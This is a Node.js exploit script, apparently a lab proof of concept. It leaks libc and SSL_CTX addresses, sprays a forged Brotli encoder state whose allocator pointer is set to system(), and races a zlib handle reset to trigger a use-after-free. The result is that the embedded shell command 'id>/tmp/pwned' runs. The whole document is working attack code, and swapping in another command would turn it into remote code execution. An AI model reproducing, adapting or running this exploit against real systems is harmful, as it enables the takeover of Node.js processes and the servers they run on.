'use strict';

const { createBrotliCompress, constants: Z } = require('node:zlib');
const tls = require('node:tls');
const util = require('node:util');

// Offsets inlined at Docker build time (no file reads at runtime).
const B = __OFFSETS_PLACEHOLDER__;
const S = B.reserveSizeAndAlign;
const SPRAY_INPUT_LEN = B.sizeof_BrotliEncoderState + S - 9 - S;

const libcOffsets = __LIBC_OFFSETS_PLACEHOLDER__;
const SYSTEM_OFF = BigInt(libcOffsets.system || '0x49f00');
const DATA_OFF = BigInt(libcOffsets.data_offset || '0x1a0000');
const SID_CTX_OFF = BigInt(libcOffsets.sid_ctx_offset || '0x188');

const INPUT = Buffer.alloc(50 * 1024);
for (let i = 0; i < INPUT.length; i++) INPUT[i] = i & 0xff;
const OUT = Buffer.alloc(200 * 1024);

// ── Phase 1: Leak libc base via Buffer.allocUnsafe ─────────────────
process.stderr.write('[*] leaking libc base...\n');

for (let i = 0; i < 500; i++) Buffer.alloc(64 + (i % 2048));

// Count EXACT pointer values. The most repeated value is always a
// main_arena address (unsorted bin fd/bk all point to the same place).
const exactCounts = new Map();
for (let round = 0; round < 300; round++) {
  const buf = Buffer.allocUnsafe(8192);
  const view = new DataView(buf.buffer, buf.byteOffset, buf.byteLength);
  for (let i = 0; i < buf.length - 7; i += 8) {
    const v = view.getBigUint64(i, true);
    if (v === 0n) continue;
    if (v > 0xffff00000000n && v < 0x1000000000000n) {
      exactCounts.set(v, (exactCounts.get(v) || 0) + 1);
    }
  }
}

const topPtr = [...exactCounts.entries()].sort((a, b) => b[1] - a[1])[0];
if (!topPtr) { process.stderr.write('[-] no mmap pointers\n'); process.exit(1); }

const libcBase = ((topPtr[0] >> 16n) << 16n) - DATA_OFF;
const systemAddr = libcBase + SYSTEM_OFF;
process.stderr.write('[+] main_arena: 0x' + topPtr[0].toString(16) +
  ' (' + topPtr[1] + ' hits)\n');
process.stderr.write('[+] libc base: 0x' + libcBase.toString(16) + '\n');
process.stderr.write('[+] system(): 0x' + systemAddr.toString(16) + '\n');

// ── Phase 2: Embed command in SSL_CTX.sid_ctx + leak address ───────
const CMD = 'id>/tmp/pwned';
const sslCtx = tls.createSecureContext({ sessionIdContext: CMD });
const desc = Object.getOwnPropertyDescriptor(
  Object.getPrototypeOf(sslCtx.context), '_external');
const ext = desc.get.call(sslCtx.context);
const extStr = util.inspect(ext);
const addrMatch = extStr.match(/External:\s*([0-9a-f]+)/i);
if (!addrMatch) { process.stderr.write('[-] no External address\n'); process.exit(1); }
const sslCtxAddr = BigInt('0x' + addrMatch[1]);
const cmdAddr = sslCtxAddr + SID_CTX_OFF;
process.stderr.write('[+] SSL_CTX: 0x' + sslCtxAddr.toString(16) + '\n');
process.stderr.write('[+] cmd "' + CMD + '" at 0x' + cmdAddr.toString(16) + '\n');

// ── Phase 3: RW segment from process.report ────────────────────────
const report = process.report.getReport();
const rj = JSON.parse(typeof report === 'string' ? report : JSON.stringify(report));

let rwSegAddr = null;
for (const h of (rj.libuv || [])) {
  const a = BigInt(h.address);
  if (a > 0x400000n && a < 0x8000000n) { rwSegAddr = a + 256n; break; }
}
if (!rwSegAddr) { process.stderr.write('[-] no rw segment\n'); process.exit(1); }
process.stderr.write('[+] rw seg: 0x' + rwSegAddr.toString(16) + '\n');

// ── Phase 4: Build spray ───────────────────────────────────────────
const SPRAY = Buffer.alloc(SPRAY_INPUT_LEN, 0);
const sw32 = (off, v) => { const o = off - 2; if (o >= 0 && o + 4 <= SPRAY.length) SPRAY.writeInt32LE(v, o); };
const su32 = (off, v) => { const o = off - 2; if (o >= 0 && o + 4 <= SPRAY.length) SPRAY.writeUInt32LE(v, o); };
const su64 = (off, v) => { const o = off - 2; if (o >= 0 && o + 8 <= SPRAY.length) SPRAY.writeBigUInt64LE(v, o); };

su64(B.off_memory_manager + B.mm_off_alloc_func, systemAddr);
su64(B.off_memory_manager + B.mm_off_free_func, 0n);
su64(B.off_memory_manager + B.mm_off_opaque, cmdAddr);

sw32(B.params_off_quality, 11);
sw32(B.params_off_lgwin || 8, 10);
sw32(B.params_off_lgblock, 16);
if (B.params_off_dict_max_quality) sw32(B.params_off_dict_max_quality, 11);
su64(B.off_input_pos, 1n);
if (B.off_remaining_metadata_bytes) su32(B.off_remaining_metadata_bytes, 0xFFFFFFFF);

const rb = B.off_ringbuffer;
su32(rb + B.rb_off_size, 1024);
su32(rb + B.rb_off_mask, 1023);
su32(rb + B.rb_off_tail_size, 0x7FFFFFFF);
su32(rb + B.rb_off_total_size, 0x80000400);
su32(rb + B.rb_off_pos, 0);
su32(rb + B.rb_off_cur_size, 0);
su64(rb + B.rb_off_data, rwSegAddr - 2n);
su64(rb + B.rb_off_buffer, rwSegAddr);

process.stderr.write('[+] spray ready\n');

// ── Phase 6: Race loop ─────────────────────────────────────────────
const ITERS = parseInt(process.env.ITERS || '400', 10);
process.stderr.write('[*] pre-creating ' + ITERS + ' spray compressors...\n');
const sprays = new Array(ITERS);
for (let i = 0; i < ITERS; i++) {
  sprays[i] = createBrotliCompress({
    params: { [Z.BROTLI_PARAM_LGWIN]: 13, [Z.BROTLI_PARAM_QUALITY]: 2 }
  });
}

process.stderr.write('[*] racing (' + ITERS + ' iterations)...\n');
for (let i = 0; i < ITERS; i++) {
  const brotli = createBrotliCompress({
    params: { [Z.BROTLI_PARAM_LGWIN]: 10, [Z.BROTLI_PARAM_QUALITY]: 11 }
  });
  const handle = brotli._handle;
  brotli.destroyed = true;
  handle.cb = () => {};
  try {
    handle.write(1, INPUT, 0, INPUT.length, OUT, 0, OUT.length);
    const delay = BigInt(5000 + (i % 200) * 100);
    const t = process.hrtime.bigint();
    while (process.hrtime.bigint() - t < delay) {}
    handle.reset();
    sprays[i]._handle.writeSync(0, SPRAY, 0, SPRAY.length, OUT, 0, OUT.length);
  } catch {}
}

setTimeout(() => {
  process.stderr.write('[-] did not fire in ' + ITERS + ' iterations\n');
  process.exit(99);
}, 5000);
